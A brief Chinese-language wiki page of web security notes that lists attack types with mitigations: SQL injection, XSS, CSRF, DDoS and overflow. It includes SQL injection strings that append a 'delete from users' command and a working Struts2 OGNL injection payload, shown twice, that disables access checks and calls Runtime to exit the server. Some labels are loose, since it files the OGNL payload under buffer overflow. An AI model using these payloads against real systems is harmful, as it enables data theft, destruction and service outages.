Welcome to the haker wiki!

# 暴力攻击
## ddos，SYN（通过简单服务器配置就可以防范，云空间自带）
## 邮件炸弹

# 脚本攻击
## sql注入
由拼sql引起,用PreparedStatement可以防范， 在springJDBC中使用NamedParameterJdbcTemplate

String sql = “select * from table where id = ”；

execute(sql + param);

param = "1 or 1=1" //拖库 “1 or 1=1； select * from whatever”

param = "1 or 1=1；delete from users"//非法修改

## Xss
在数据交互里掺杂可运行脚本，例如在输入框里输入script alert('whatever js can do!'); /script

防范方法是输入校验，转译尖括号<>

## csrf（请求伪造）
一般与中间人攻击配合。例如：免费WIFI，Netty做代理拆包，粘包

https ssl tls 可防范此问题

## 重定向（钓鱼网站）

# 高级攻击
## sniffer端口扫描
## 缓存溢出
struts2 ognl 溢出 直接获得shell。 

OGNL引擎代码转义


?('\u0023_memberAccess[\'allowStaticMethodAccess\']')(meh)=true&(aaa)(('\u0023context[\'xwork.MethodAccessor.denyMethodExecution\']\u003d\u0023foo')(\u0023foo\u003dnew%20java.lang.Boolean("false")))&(asdf)(('\u0023rt.exit(1)')(\u0023rt\u003d@java.lang.Runtime@getRuntime()))=1


OGNL引擎代码转义


?('#_memberAccess['allowStaticMethodAccess']')(meh)=true&(aaa)(('#context['xwork.MethodAccessor.denyMethodExecution']=#foo')(#foo=new%20java.lang.Boolean("false")))&(asdf)(('#rt.exit(1)')(#rt=@java.lang.Runtime@getRuntime()))=1


oracle php 驱动 参数过大导致溢出，限制参数大小可防范。

